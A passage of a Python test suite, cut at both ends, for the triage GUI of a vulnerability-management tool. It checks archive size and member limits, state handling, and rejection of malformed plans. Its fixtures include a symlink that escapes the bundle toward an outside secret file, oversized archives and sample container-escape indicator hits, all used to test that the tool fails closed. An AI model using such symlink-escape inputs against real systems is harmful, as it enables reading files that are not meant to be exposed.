                "  triageFiles: [{ rel_path: 'TRIAGE_REPORT.md', kind: 'markdown', content: '# OK' }],",
                "  triageActiveFile: { rel_path: 'TRIAGE_REPORT.md', kind: 'markdown', content: '# OK' },",
                "  triageInspectRef: { triage_id: 'trg_v1_aaaaaaaaaaaaaaaa' },",
                "  triageBanner: { kind: 'ok', title: 'Packed', hits: [] },",
                "  triageWaiverEvidence: { triage_id: 'trg_v1_aaaaaaaaaaaaaaaa' },",
                "  manifestVerify: { verified: true }",
                "};",
                _extract_fn(script_src, "appendInlineMd"),
                _extract_fn(script_src, "renderSafeMarkdown"),
                _extract_fn(script_src, "renderTriageInspector"),
                _extract_fn(script_src, "loadLoopbackRunData"),
                "// 1. Same-run reload MUST preserve all 6 Tab 8 / verify fields",
                "loadLoopbackRunData('run-A');",
                "if (state.triageFiles.length !== 1) throw new Error('triageFiles cleared on same-run reload');",
                "if (!state.triageActiveFile) throw new Error('triageActiveFile cleared on same-run reload');",
                "if (!state.triageInspectRef) throw new Error('triageInspectRef cleared on same-run reload');",
                "if (!state.triageBanner) throw new Error('triageBanner cleared on same-run reload');",
                "if (!state.triageWaiverEvidence) throw new Error('triageWaiverEvidence cleared on same-run reload');",
                "if (!state.manifestVerify) throw new Error('manifestVerify cleared on same-run reload');",
                "// 2. Different-run switch MUST clear all 6 fields",
                "loadLoopbackRunData('run-B');",
                "if (state.triageFiles.length !== 0) throw new Error('triageFiles not cleared on run switch');",
                "if (state.triageActiveFile !== null) throw new Error('triageActiveFile not cleared on run switch');",
                "if (state.triageInspectRef !== null) throw new Error('triageInspectRef not cleared on run switch');",
                "if (state.triageBanner !== null) throw new Error('triageBanner not cleared on run switch');",
                "if (state.triageWaiverEvidence !== null) throw new Error('triageWaiverEvidence not cleared on run switch');",
                "if (state.manifestVerify !== null) throw new Error('manifestVerify not cleared on run switch');",
                "// 3. IOC hits render rel_path + evidence_excerpt and fallbacks",
                "state.triageBanner = {",
                "  kind: 'danger', title: 'SUSPICIOUS',",
                "  hits: [",
                "    { severity: 'critical', rule_id: 'ioc_runc', rel_path: 'artifacts/edge/sub/events.jsonl', evidence_excerpt: '/proc/self/fd/9 escape' },",
                "    { severity: 'high', rule_id: 'ioc_fb', artifact_id: 'linux_auth', rationale: 'suspicious root login' }",
                "  ]",
                "};",
                "renderTriageInspector();",
                "var bannerTxt = collectText(elems['vpp-trg-res-banner']);",
                "if (bannerTxt.indexOf('artifacts/edge/sub/events.jsonl') < 0) throw new Error('missing rel_path: ' + bannerTxt);",
                "if (bannerTxt.indexOf('/proc/self/fd/9 escape') < 0) throw new Error('missing evidence_excerpt: ' + bannerTxt);",
                "if (bannerTxt.indexOf('linux_auth') < 0) throw new Error('missing artifact_id fallback: ' + bannerTxt);",
                "if (bannerTxt.indexOf('suspicious root login') < 0) throw new Error('missing rationale fallback: ' + bannerTxt);",
                "// 4. renderSafeMarkdown caps DOM for > 262144 chars and > 2000 lines",
                "var cBigChars = makeNode('div');",
                "renderSafeMarkdown(cBigChars, 'A'.repeat(270000));",
                "if (countNodes(cBigChars) > 5) throw new Error('DOM not capped for >262144 chars: ' + countNodes(cBigChars));",
                "var pre1 = cBigChars.children[0].children[1];",
                "if (!pre1 || pre1.tagName !== 'PRE' || pre1.className.indexOf('vpp-code-view') < 0) throw new Error('missing pre.vpp-code-view for char cap');",
                "var cBigLines = makeNode('div');",
                "renderSafeMarkdown(cBigLines, Array(2100).fill('- item').join('\\n'));",
                "if (countNodes(cBigLines) > 5) throw new Error('DOM not capped for >2000 lines: ' + countNodes(cBigLines));",
                "var pre2 = cBigLines.children[0].children[1];",
                "if (!pre2 || pre2.tagName !== 'PRE' || pre2.className.indexOf('vpp-code-view') < 0) throw new Error('missing pre.vpp-code-view for line cap');",
                "// 5. Small Markdown still renders structured headings/paragraphs normally",
                "var cSmall = makeNode('div');",
                "renderSafeMarkdown(cSmall, '# Title\\n\\nHello **world**');",
                "if (cSmall.children[0].children[0].tagName !== 'H2') throw new Error('normal markdown heading broken');",
                "// 6. Adversarial inline backtick spam stays bounded per line",
                "var cInlineSpam = makeNode('div');",
                "renderSafeMarkdown(cInlineSpam, Array(500).fill('`x`').join(' '));",
                "if (countNodes(cInlineSpam) > 450) throw new Error('inline backtick spam not bounded: ' + countNodes(cInlineSpam));",
                "console.log('TAB8_JS_BEHAVIOR_OK');",
            ]
        )
        run_res = subprocess.run([node_bin, "-e", harness_js], capture_output=True, text=True)
        assert run_res.returncode == 0, f"Tab 8 JS harness failed: {run_res.stderr}\n{run_res.stdout}"
        assert "TAB8_JS_BEHAVIOR_OK" in run_res.stdout


def test_gui_inspect_matches_packager_sealed_entry_cap_and_skips_oversized_nonselected_tar_members(
    tmp_path: Path,
) -> None:
    """F-PR-06-SEAM: GUI inspection matches _MAX_SEALED_BUNDLE_FILES (4160/8320) and skips >2MiB non-selected tar members."""
    ws_dir = tmp_path / "ws_fpr06_seam"
    db_path = _seed_bod_3day_db(ws_dir)

    clean_art = ws_dir / "clean_arts"
    clean_art.mkdir(parents=True)
    (clean_art / "linux_processes.json").write_text('{"processes": []}\n', encoding="utf-8")
    (clean_art / "linux_sockets.txt").write_text("tcp LISTEN 0.0.0.0:443\n", encoding="utf-8")
    (clean_art / "linux_auth.log").write_text("Jun 15 Accepted publickey\n", encoding="utf-8")
    (clean_art / "linux_persistence.txt").write_text("# clean\n", encoding="utf-8")
    (clean_art / "linux_container_metadata.txt").write_text("runc 1.1.12\n", encoding="utf-8")
    (clean_art / "linux_web_proxy.log").write_text("GET /health 200\n", encoding="utf-8")

    with VppDatabase(db_path, read_only=True) as ro_db:
        plan = build_triage_plan(ro_db, run_id="run-gui-triage-01", strict_4factor=True)

    base_bundle_dir = ws_dir / "base_bundle"
    pack_triage_evidence(
        plan=plan,
        artifacts_source=clean_art,
        output_dir=base_bundle_dir,
        hmac_key=None,
    )

    # Collect all sealed files from base_bundle_dir except SHA256SUMS and manifest
    sealed_blobs: Dict[str, bytes] = {}
    for root_s, _dirs, fnames in os.walk(base_bundle_dir):
        for fn in fnames:
            fp = Path(root_s) / fn
            rel_posix = fp.relative_to(base_bundle_dir).as_posix()
            if rel_posix in ("SHA256SUMS", "triage_evidence_manifest.json"):
                continue
            sealed_blobs[rel_posix] = fp.read_bytes()

    # Deterministic incompressible > 2 MiB JSON payload (stays well below 25:1 gzip ratio)
    def _incompressible_hex(target_len: int, seed_prefix: bytes) -> bytes:
        return hashlib.shake_256(seed_prefix).hexdigest((target_len + 1) // 2).encode("ascii")[:target_len]

    large_json_bytes = b'{"blob":"' + _incompressible_hex(2_150_000, b"large-json-") + b'"}\n'
    assert len(large_json_bytes) > 2 * 1024 * 1024
    sealed_blobs["artifacts/000_large.json"] = large_json_bytes

    # Add 4120 small files so total sealed regular files > 4096 and <= 4160 (_MAX_SEALED_BUNDLE_FILES)
    for idx in range(4120):
        digest_tag = hashlib.sha256(f"bulk-{idx}".encode("ascii")).hexdigest()[:24]
        sealed_blobs[f"artifacts/bulk/f_{idx:04d}.txt"] = f"item={idx} tag={digest_tag}\n".encode("ascii")

    # Reseal SHA256SUMS and manifest.integrity.sha256sums_sha256
    sha_lines = [
        f"{hashlib.sha256(sealed_blobs[rel]).hexdigest()}  {rel}"
        for rel in sorted(sealed_blobs.keys())
    ]
    sha256sums_bytes = ("\n".join(sha_lines) + "\n").encode("utf-8")
    manifest_obj = json.loads((base_bundle_dir / "triage_evidence_manifest.json").read_text(encoding="utf-8"))
    manifest_obj["integrity"]["sha256sums_sha256"] = hashlib.sha256(sha256sums_bytes).hexdigest()
    manifest_bytes = (json.dumps(manifest_obj, indent=2, sort_keys=True) + "\n").encode("utf-8")

    # Stream artifacts/000_large.json and the 4120 bulk files BEFORE TRIAGE_REPORT.md in the .tar.gz
    sealed_tgz = ws_dir / "sealed_4120_with_large.tar.gz"
    ordered_members = ["artifacts/000_large.json"] + [
        f"artifacts/bulk/f_{idx:04d}.txt" for idx in range(4120)
    ]
    remaining_members = [
        rel for rel in sorted(sealed_blobs.keys())
        if rel != "artifacts/000_large.json" and not rel.startswith("artifacts/bulk/")
    ]
    with tarfile.open(sealed_tgz, mode="w:gz", compresslevel=1) as tf:
        for rel in ordered_members + remaining_members:
            raw = sealed_blobs[rel]
            ti = tarfile.TarInfo(name=rel)
            ti.size = len(raw)
            ti.mode = 0o600
            tf.addfile(ti, io.BytesIO(raw))
        for meta_rel, meta_raw in (("SHA256SUMS", sha256sums_bytes), ("triage_evidence_manifest.json", manifest_bytes)):
            ti = tarfile.TarInfo(name=meta_rel)
            ti.size = len(meta_raw)
            ti.mode = 0o600
            tf.addfile(ti, io.BytesIO(meta_raw))

    # Archive containing ONLY an oversized allowlisted file (> 2 MiB) -> default inspect MUST still raise 400
    only_large_tgz = ws_dir / "only_large.tar.gz"
    with tarfile.open(only_large_tgz, mode="w:gz", compresslevel=1) as tf:
        ti = tarfile.TarInfo(name="artifacts/000_large.json")
        ti.size = len(large_json_bytes)
        tf.addfile(ti, io.BytesIO(large_json_bytes))

    # Archive with > 8320 tar headers (8325 dirs + incompressible anchor so ratio stays < 25:1) -> MUST fail closed
    too_many_headers_tgz = ws_dir / "too_many_headers.tar.gz"
    anchor_bytes = _incompressible_hex(512 * 1024, b"hdr-anchor-")
    with tarfile.open(too_many_headers_tgz, mode="w:gz", compresslevel=1) as tf:
        ti_a = tarfile.TarInfo(name="artifacts/anchor.txt")
        ti_a.size = len(anchor_bytes)
        tf.addfile(ti_a, io.BytesIO(anchor_bytes))
        for idx in range(8325):
            ti_d = tarfile.TarInfo(name=f"d_{idx:05d}")
            ti_d.type = tarfile.DIRTYPE
            ti_d.mode = 0o700
            tf.addfile(ti_d)

    # Directory bundle exceeding _MAX_SEALED_BUNDLE_FILES (4161 regular files) -> MUST fail closed (no truncation)
    too_many_dir = ws_dir / "too_many_dir"
    too_many_sub = too_many_dir / "artifacts" / "many"
    too_many_sub.mkdir(parents=True)
    for idx in range(4161):
        (too_many_sub / f"f_{idx:04d}.txt").write_bytes(b"x\n")

    cfg = GuiServerConfig(db_path=db_path, allow_write=False, workspace_root=ws_dir)
    with _running_gui_server(cfg) as srv:
        port, csrf = srv.server_port, srv.csrf_token

        # 1. Default inspect (rel_path=None) skips >2 MiB artifacts/000_large.json, lists all 4120+, returns TRIAGE_REPORT.md
        st, body = _rpc_post(
            port,
            csrf,
            "gui_inspect_triage_artifact",
            {"bundle_dir": "sealed_4120_with_large.tar.gz"},
        )
        assert st == 200 and body["ok"] is True, body
        res = body["result"]
        assert res["rel_path"] == "TRIAGE_REPORT.md"
        assert "TRIAGE_REPORT.md" in res["available_files"]
        assert "artifacts/000_large.json" in res["available_files"]
        assert len(res["available_files"]) >= 4120
        assert res["content"].strip() != ""

        # 2. gui_verify_triage_bundle on the same 4120+ file .tar.gz succeeds and returns TRIAGE_REPORT.md + available_files
        st_v, body_v = _rpc_post(
            port,
            csrf,
            "gui_verify_triage_bundle",
            {"target": "sealed_4120_with_large.tar.gz", "record_in_db": False},
        )
        assert st_v == 200 and body_v["ok"] is True, body_v
        vres = body_v["result"]
        assert vres["verified"] is True and vres["integrity_ok"] is True
        assert isinstance(vres["report_markdown"], str) and vres["report_markdown"].strip() != ""
        assert "artifacts/000_large.json" in vres["available_files"]
        assert len(vres["available_files"]) >= 4120

        # 3. Explicitly requesting >2 MiB artifacts/000_large.json MUST fail closed (HTTP 400)
        st_lg, body_lg = _rpc_post(
            port,
            csrf,
            "gui_inspect_triage_artifact",
            {"bundle_dir": "sealed_4120_with_large.tar.gz", "rel_path": "artifacts/000_large.json"},
        )
        assert st_lg == 400 and body_lg["ok"] is False
        assert "exceeds 2097152 byte inspector cap" in body_lg["error"]

        # 4. Archive with ONLY an oversized allowlisted file MUST still fail closed on default inspect
        st_ol, body_ol = _rpc_post(
            port,
            csrf,
            "gui_inspect_triage_artifact",
            {"bundle_dir": "only_large.tar.gz"},
        )
        assert st_ol == 400 and body_ol["ok"] is False
        assert "exceeds 2097152 byte inspector cap" in body_ol["error"]

        # 5. Archive with > 8320 tar headers MUST fail closed (HTTP 400)
        st_hdr, body_hdr = _rpc_post(
            port,
            csrf,
            "gui_inspect_triage_artifact",
            {"bundle_dir": "too_many_headers.tar.gz"},
        )
        assert st_hdr == 400 and body_hdr["ok"] is False
        assert "member count" in body_hdr["error"].lower()

        # 6. Directory bundle with > 4160 regular files MUST fail closed (HTTP 400, no silent truncation)
        st_dir, body_dir = _rpc_post(
            port,
            csrf,
            "gui_inspect_triage_artifact",
            {"bundle_dir": "too_many_dir"},
        )
        assert st_dir == 400 and body_dir["ok"] is False
        assert "member count" in body_dir["error"].lower()


def test_gui_verify_and_pack_no_post_commit_http400_state_tear_on_tar_zip_or_oversized_report(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """F-PR-10: Post-commit preview limits (.tar/.zip/>64MiB/>2MiB report) never cause HTTP 400 state tear."""
    import hmac as hmac_mod
    import zipfile
    import vulnparse_pin.triage.packager as pk_mod
    import vulnparse_pin.ui.gui_triage_handlers as gth_mod

    hmac_secret = "fpr10-state-tear-hmac-secret-2026"
    monkeypatch.setenv(TRIAGE_HMAC_ENV, hmac_secret)

    ws_dir = tmp_path / "ws_fpr10"
    db_path = _seed_bod_3day_db(ws_dir)

    clean_art = ws_dir / "clean_arts"
    clean_art.mkdir(parents=True)
    (clean_art / "linux_processes.json").write_text('{"processes": []}\n', encoding="utf-8")
    (clean_art / "linux_sockets.txt").write_text("tcp LISTEN 0.0.0.0:443\n", encoding="utf-8")
    (clean_art / "linux_auth.log").write_text("Jun 15 Accepted publickey\n", encoding="utf-8")
    (clean_art / "linux_persistence.txt").write_text("# clean\n", encoding="utf-8")
    (clean_art / "linux_container_metadata.txt").write_text("runc 1.1.12\n", encoding="utf-8")
    (clean_art / "linux_web_proxy.log").write_text("GET /health 200\n", encoding="utf-8")

    with VppDatabase(db_path, read_only=True) as ro_db:
        base_plan = build_triage_plan(ro_db, run_id="run-gui-triage-01", strict_4factor=True)

    cached_big_md = (
        b"# Oversized Forensic Triage Report\n\n"
        + hashlib.shake_256(b"fpr10-report-blob").hexdigest(1_052_000).encode("ascii")
        + b"\n"
    )
    assert len(cached_big_md) > gth_mod._MAX_INSPECT_BYTES

    def _build_signed_bundle_dir(name: str, tid: str, *, oversized_report: bool = False) -> Path:
        p_copy = json.loads(json.dumps(base_plan))
        p_copy["triage_id"] = tid
        bdir = ws_dir / name
        pack_triage_evidence(
            plan=p_copy,
            artifacts_source=clean_art,
            output_dir=bdir,
            hmac_key=hmac_secret,
        )
        if oversized_report:
            (bdir / "TRIAGE_REPORT.md").write_bytes(cached_big_md)
            blobs: Dict[str, bytes] = {}
            for root_s, _dirs, fnames in os.walk(bdir):
                for fn in fnames:
                    fp = Path(root_s) / fn
                    rel_p = fp.relative_to(bdir).as_posix()
                    if rel_p in ("SHA256SUMS", "triage_evidence_manifest.json"):
                        continue
                    blobs[rel_p] = fp.read_bytes()
            sha_lines = [f"{hashlib.sha256(blobs[r]).hexdigest()}  {r}" for r in sorted(blobs.keys())]
            sha_bytes = ("\n".join(sha_lines) + "\n").encode("utf-8")
            (bdir / "SHA256SUMS").write_bytes(sha_bytes)
            man_path = bdir / "triage_evidence_manifest.json"
            man_obj = json.loads(man_path.read_text(encoding="utf-8"))
            man_body = {k: v for k, v in man_obj.items() if k != "integrity"}
            canon_body = pk_mod._canonical_json_bytes(man_body)
            man_obj["integrity"]["payload_sha256"] = hashlib.sha256(canon_body).hexdigest()
            man_obj["integrity"]["sha256sums_sha256"] = hashlib.sha256(sha_bytes).hexdigest()
            man_obj["integrity"]["hmac_sha256"] = hmac_mod.new(
                hmac_secret.encode("utf-8"), canon_body + b"\n" + sha_bytes, hashlib.sha256
            ).hexdigest()
            man_path.write_text(json.dumps(man_obj, indent=2, sort_keys=True) + "\n", encoding="utf-8")
        return bdir

    def _dir_to_tar(src_dir: Path, out_tar: Path, mode: str) -> None:
        tar_kw: Dict[str, Any] = {"compresslevel": 1} if "gz" in mode else {}
        with tarfile.open(out_tar, mode=mode, **tar_kw) as tf:
            for root_s, _dirs, fnames in os.walk(src_dir):
                for fn in sorted(fnames):
                    fp = Path(root_s) / fn
                    rel_p = fp.relative_to(src_dir).as_posix()
                    raw = fp.read_bytes()
                    ti = tarfile.TarInfo(name=rel_p)
                    ti.size = len(raw)
                    ti.mode = 0o600
                    tf.addfile(ti, io.BytesIO(raw))

    def _dir_to_zip(src_dir: Path, out_zip: Path) -> None:
        with zipfile.ZipFile(out_zip, mode="w", compression=zipfile.ZIP_DEFLATED) as zf:
            for root_s, _dirs, fnames in os.walk(src_dir):
                for fn in sorted(fnames):
                    fp = Path(root_s) / fn
                    rel_p = fp.relative_to(src_dir).as_posix()
                    zf.writestr(rel_p, fp.read_bytes())

    # (a) Valid uncompressed .tar bundle
    tid_tar = "trg_v1_a100000000000001"
    tar_src = _build_signed_bundle_dir("src_tar", tid_tar)
    _dir_to_tar(tar_src, ws_dir / "bundle_valid.tar", mode="w")

    # (b) Valid .zip bundle
    tid_zip = "trg_v1_a100000000000002"
    zip_src = _build_signed_bundle_dir("src_zip", tid_zip)
    _dir_to_zip(zip_src, ws_dir / "bundle_valid.zip")

    # (c) Valid directory bundle with > 2 MiB TRIAGE_REPORT.md
    tid_dir_big = "trg_v1_a100000000000003"
    _build_signed_bundle_dir("dir_oversized_report", tid_dir_big, oversized_report=True)

    # (d) Valid .tar.gz bundle with > 2 MiB TRIAGE_REPORT.md
    tid_tgz_big = "trg_v1_a100000000000004"
    tgz_big_src = _build_signed_bundle_dir("src_tgz_big", tid_tgz_big, oversized_report=True)
    _dir_to_tar(tgz_big_src, ws_dir / "tgz_oversized_report.tar.gz", mode="w:gz")

    # (e) Valid .tar.gz bundle for > 64 MiB preview cap test (via monkeypatched _MAX_ARCHIVE_INSPECT_BYTES)
    tid_over_cap = "trg_v1_a100000000000005"
    over_cap_src = _build_signed_bundle_dir("src_over_cap", tid_over_cap)
    _dir_to_tar(over_cap_src, ws_dir / "tgz_over_archive_cap.tar.gz", mode="w:gz")

    def _ledger_count() -> int:
        with VppDatabase(db_path, read_only=True) as ro_db:
            row = ro_db.execute("SELECT COUNT(*) FROM ledger_events WHERE run_id = ?", ["run-gui-triage-01"]).fetchone()
            return int(row[0]) if row else 0

    cfg = GuiServerConfig(db_path=db_path, allow_write=True, workspace_root=ws_dir)
    with _running_gui_server(cfg) as srv:
        port, csrf = srv.server_port, srv.csrf_token
        origin = f"http://127.0.0.1:{port}"

        # (a) Verify .tar -> HTTP 200, VERIFIED in DB, ledger incremented, report_markdown=None; direct inspect -> 400
        led_before = _ledger_count()
        st, body = _rest_post(
            port, "/api/triage/verify", csrf,
            {"target": "bundle_valid.tar", "require_hmac": True, "record_in_db": True},
            origin=origin,
        )
        assert st == 200 and body["ok"] is True, body
        assert body["result"]["verified"] is True and body["result"]["recorded_in_db"] is True
        assert body["result"]["report_markdown"] is None and body["result"]["available_files"] == []
        assert _ledger_count() == led_before + 1
        with VppDatabase(db_path, read_only=True) as ro_db:
            r_tar = get_triage_run(ro_db, triage_id=tid_tar, run_id="run-gui-triage-01")
            assert r_tar is not None and r_tar["status"] == "VERIFIED"
        st_i, body_i = _rpc_post(port, csrf, "gui_inspect_triage_artifact", {"bundle_dir": "bundle_valid.tar"})
        assert st_i == 400 and body_i["ok"] is False

        # (b) Verify .zip -> HTTP 200, VERIFIED in DB, ledger incremented, report_markdown=None; direct inspect -> 400
        led_before = _ledger_count()
        st, body = _rest_post(
            port, "/api/triage/verify", csrf,
            {"target": "bundle_valid.zip", "require_hmac": True, "record_in_db": True},
            origin=origin,
        )
        assert st == 200 and body["ok"] is True, body
        assert body["result"]["verified"] is True and body["result"]["recorded_in_db"] is True
        assert body["result"]["report_markdown"] is None and body["result"]["available_files"] == []
        assert _ledger_count() == led_before + 1
        with VppDatabase(db_path, read_only=True) as ro_db:
            r_zip = get_triage_run(ro_db, triage_id=tid_zip, run_id="run-gui-triage-01")
            assert r_zip is not None and r_zip["status"] == "VERIFIED"
        st_i, body_i = _rpc_post(port, csrf, "gui_inspect_triage_artifact", {"bundle_dir": "bundle_valid.zip"})
        assert st_i == 400 and body_i["ok"] is False

        # (c) Verify dir with >2 MiB TRIAGE_REPORT.md -> HTTP 200, report_markdown=None, available_files populated
        led_before = _ledger_count()
        st, body = _rest_post(
            port, "/api/triage/verify", csrf,
            {"target": "dir_oversized_report", "require_hmac": True, "record_in_db": True},
            origin=origin,
        )
        assert st == 200 and body["ok"] is True, body
        assert body["result"]["verified"] is True and body["result"]["recorded_in_db"] is True
        assert body["result"]["report_markdown"] is None
        assert "PLAYBOOK.md" in body["result"]["available_files"]
        assert "TRIAGE_REPORT.md" in body["result"]["available_files"]
        assert _ledger_count() == led_before + 1
        with VppDatabase(db_path, read_only=True) as ro_db:
            r_dir = get_triage_run(ro_db, triage_id=tid_dir_big, run_id="run-gui-triage-01")
            assert r_dir is not None and r_dir["status"] == "VERIFIED"

        # Default dir inspect falls back to PLAYBOOK.md; explicit oversized TRIAGE_REPORT.md returns HTTP 400
        st_def, body_def = _rpc_post(port, csrf, "gui_inspect_triage_artifact", {"bundle_dir": "dir_oversized_report"})
        assert st_def == 200 and body_def["ok"] is True, body_def
        assert body_def["result"]["rel_path"] == "PLAYBOOK.md"
        assert "TRIAGE_REPORT.md" in body_def["result"]["available_files"]
        st_exp, body_exp = _rpc_post(
            port, csrf, "gui_inspect_triage_artifact",
            {"bundle_dir": "dir_oversized_report", "rel_path": "TRIAGE_REPORT.md"},
        )
        assert st_exp == 400 and body_exp["ok"] is False

        # (d) Verify .tar.gz with >2 MiB TRIAGE_REPORT.md -> HTTP 200, report_markdown=None, available_files populated
        led_before = _ledger_count()
        st, body = _rest_post(
            port, "/api/triage/verify", csrf,
            {"target": "tgz_oversized_report.tar.gz", "require_hmac": True, "record_in_db": True},
            origin=origin,
        )
        assert st == 200 and body["ok"] is True, body
        assert body["result"]["verified"] is True and body["result"]["recorded_in_db"] is True
        assert body["result"]["report_markdown"] is None
        assert "PLAYBOOK.md" in body["result"]["available_files"]
        assert _ledger_count() == led_before + 1
        st_exp_t, body_exp_t = _rpc_post(
            port, csrf, "gui_inspect_triage_artifact",
            {"bundle_dir": "tgz_oversized_report.tar.gz", "rel_path": "TRIAGE_REPORT.md"},
        )
        assert st_exp_t == 400 and body_exp_t["ok"] is False

        # (e) Verify .tar.gz exceeding _MAX_ARCHIVE_INSPECT_BYTES preview cap -> HTTP 200, report_markdown=None
        led_before = _ledger_count()
        with monkeypatch.context() as mp:
            mp.setattr(gth_mod, "_MAX_ARCHIVE_INSPECT_BYTES", 1024)
            st, body = _rest_post(
                port, "/api/triage/verify", csrf,
                {"target": "tgz_over_archive_cap.tar.gz", "require_hmac": True, "record_in_db": True},
                origin=origin,
            )
            assert st == 200 and body["ok"] is True, body
            assert body["result"]["verified"] is True and body["result"]["recorded_in_db"] is True
            assert body["result"]["report_markdown"] is None and body["result"]["available_files"] == []
            assert _ledger_count() == led_before + 1
            with VppDatabase(db_path, read_only=True) as ro_db:
                r_cap = get_triage_run(ro_db, triage_id=tid_over_cap, run_id="run-gui-triage-01")
                assert r_cap is not None and r_cap["status"] == "VERIFIED"
            st_ic, body_ic = _rpc_post(
                port, csrf, "gui_inspect_triage_artifact", {"bundle_dir": "tgz_over_archive_cap.tar.gz"}
            )
            assert st_ic == 400 and body_ic["ok"] is False

        # (f) Pack with >2 MiB TRIAGE_REPORT.md -> HTTP 200, PACKED in DB, ledger incremented, report_markdown=None
        st_p, body_p = _rpc_post(
            port, csrf, "gui_create_triage_plan",
            {"run_id": "run-gui-triage-01", "output_dir": "kits/pack_big_report"},
        )
        assert st_p == 200 and body_p["ok"] is True
        tid_pack_big = body_p["result"]["triage_id"]
        led_before = _ledger_count()
        oversized_md_str = cached_big_md.decode("ascii")
        with monkeypatch.context() as mp:
            mp.setattr(pk_mod, "_render_triage_reports", lambda _mb: (oversized_md_str, "<html></html>"))
            st_pk, body_pk = _rpc_post(
                port, csrf, "gui_pack_triage_evidence",
                {
                    "plan": tid_pack_big,
                    "artifacts_dir": "clean_arts",
                    "output_dir": "triage_evidence/pack_big_report",
                },
            )
        assert st_pk == 200 and body_pk["ok"] is True, body_pk
        assert body_pk["result"]["recorded_in_db"] is True
        assert body_pk["result"]["report_markdown"] is None
        assert "PLAYBOOK.md" in body_pk["result"]["available_files"]
        assert _ledger_count() == led_before + 1
        with VppDatabase(db_path, read_only=True) as ro_db:
            r_pk = get_triage_run(ro_db, triage_id=tid_pack_big, run_id="run-gui-triage-01")
            assert r_pk is not None and r_pk["status"] == "PACKED"

        # (g) Symlink inside bundle during verify STILL fails closed HTTP 400 BEFORE DB commit (PLANNED preserved)
        tid_sym = "trg_v1_a100000000000006"
        sym_plan = json.loads(json.dumps(base_plan))
        sym_plan["triage_id"] = tid_sym
        with VppDatabase(db_path, read_only=False) as rw_db:
            save_triage_run(rw_db, run_id="run-gui-triage-01", plan=sym_plan, bundle_path=str(ws_dir / "sym_bundle"))
        sym_dir = _build_signed_bundle_dir("sym_bundle", tid_sym)
        outside_secret = tmp_path / "outside_sym_secret.txt"
        outside_secret.write_text("do-not-read\n", encoding="utf-8")
        os.symlink(outside_secret, sym_dir / "artifacts" / "evil_sym.txt")
        led_before = _ledger_count()
        st_sym, body_sym = _rest_post(
            port, "/api/triage/verify", csrf,
            {"target": "sym_bundle", "require_hmac": True, "record_in_db": True},
            origin=origin,
        )
        assert st_sym == 400 and body_sym["ok"] is False
        assert _ledger_count() == led_before
        with VppDatabase(db_path, read_only=True) as ro_db:
            r_sym = get_triage_run(ro_db, triage_id=tid_sym, run_id="run-gui-triage-01")
            assert r_sym is not None and r_sym["status"] == "PLANNED"


def test_fv3_02_and_03_gui_pack_non_finite_plan_json_and_decisions_d_lock_rollback(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """FV3-02 & FV3-03: _load_plan_for_gui_pack rejects NaN/Infinity fail-fast; new decisions.d/ rollback removes .vpp.lock."""
    import vulnparse_pin.ui.gui_triage_handlers as gth_mod

    ws_dir = tmp_path / "ws_fv3_02_03"
    db_path = _seed_bod_3day_db(ws_dir)

    clean_art = ws_dir / "clean_arts"
    clean_art.mkdir(parents=True)
    (clean_art / "linux_processes.json").write_text('{"processes": []}\n', encoding="utf-8")
    (clean_art / "linux_sockets.txt").write_text("tcp LISTEN 0.0.0.0:443\n", encoding="utf-8")
    (clean_art / "linux_auth.log").write_text("Jun 15 Accepted publickey\n", encoding="utf-8")
    (clean_art / "linux_persistence.txt").write_text("# clean\n", encoding="utf-8")
    (clean_art / "linux_container_metadata.txt").write_text("runc 1.1.12\n", encoding="utf-8")
    (clean_art / "linux_web_proxy.log").write_text("GET /health 200\n", encoding="utf-8")

    # 1. FV3-03: Non-finite JSON constants (NaN / Infinity / -Infinity) rejected fail-fast at parse time
    cfg = GuiServerConfig(db_path=db_path, allow_write=True, workspace_root=ws_dir)
    gui_app = VppGuiApp(cfg)
    pack_called = {"called": False}

    def _forbid_pack(*_a: Any, **_kw: Any) -> Any:
        pack_called["called"] = True
        raise AssertionError("pack_triage_evidence must not be called when triage_plan.json has non-finite JSON")

    with monkeypatch.context() as mp:
        mp.setattr(gth_mod, "pack_triage_evidence", _forbid_pack)
        for idx, tok in enumerate(("NaN", "Infinity", "-Infinity")):
            bad_plan = ws_dir / f"bad_plan_{idx}.json"
            bad_plan.write_text(
                f'{{"schema_version": "TriagePlan@1.0", "triage_id": "trg_v1_aaaaaaaaaaaaaaaa", '
                f'"run_id": "run-gui-triage-01", "score": {tok}}}\n',
                encoding="utf-8",
            )
            with pytest.raises(ValueError, match=r"Non-finite JSON constant"):
                gui_app._load_plan_for_gui_pack(str(bad_plan), run_id="run-gui-triage-01")
            with pytest.raises(ValueError, match=r"Non-finite JSON constant"):
                gui_app.dispatch(
                    "gui_pack_triage_evidence",
                    {
                        "plan": str(bad_plan),
                        "artifacts_dir": "clean_arts",
                        "output_dir": f"triage_evidence/bad_plan_{idx}",
                    },
                )
    assert pack_called["called"] is False

    # Also verify HTTP /api/rpc returns 400 fail-closed on NaN plan JSON
    nan_plan = ws_dir / "bad_plan_http.json"
    nan_plan.write_text(
        '{"schema_version": "TriagePlan@1.0", "triage_id": "trg_v1_bbbbbbbbbbbbbbbb", "x": NaN}\n',
        encoding="utf-8",
    )
    with _running_gui_server(cfg) as srv:
        st_nan, body_nan = _rpc_post(
            srv.server_port,
            srv.csrf_token,
            "gui_pack_triage_evidence",
            {"plan": "bad_plan_http.json", "artifacts_dir": "clean_arts", "output_dir": "triage_evidence/nan_http"},
        )
        assert st_nan == 400 and body_nan["ok"] is False
        assert "non-finite json constant" in body_nan["error"].lower()

    # 2a. FV3-02 (DB rollback after Target 1 wrote to newly created non-existent decisions.d/):
    # Must unlink decisions.d/.vpp.lock so decisions.d/ is completely removed on rollback!
    plan_res = gui_app.dispatch(
        "gui_create_triage_plan",
        {"run_id": "run-gui-triage-01", "output_dir": "kits/fv3_02_db_rb"},
    )
    tid_1 = plan_res["triage_id"]
    frags_dir_1 = ws_dir / "decisions.d"
    assert not frags_dir_1.exists()
    cfg_dec1 = GuiServerConfig(
        db_path=db_path, allow_write=True, decisions_path=frags_dir_1, workspace_root=ws_dir
    )
    app_dec1 = VppGuiApp(cfg_dec1)
    with monkeypatch.context() as mp:
        mp.setattr(
            gth_mod,
            "_append_rechained_ledger_events_to_db",
            lambda *_a, **_kw: (_ for _ in ()).throw(RuntimeError("injected DB ledger failure after fragment write")),
        )
        with pytest.raises(RuntimeError, match="injected DB ledger failure"):
            app_dec1.dispatch(
                "gui_pack_triage_evidence",
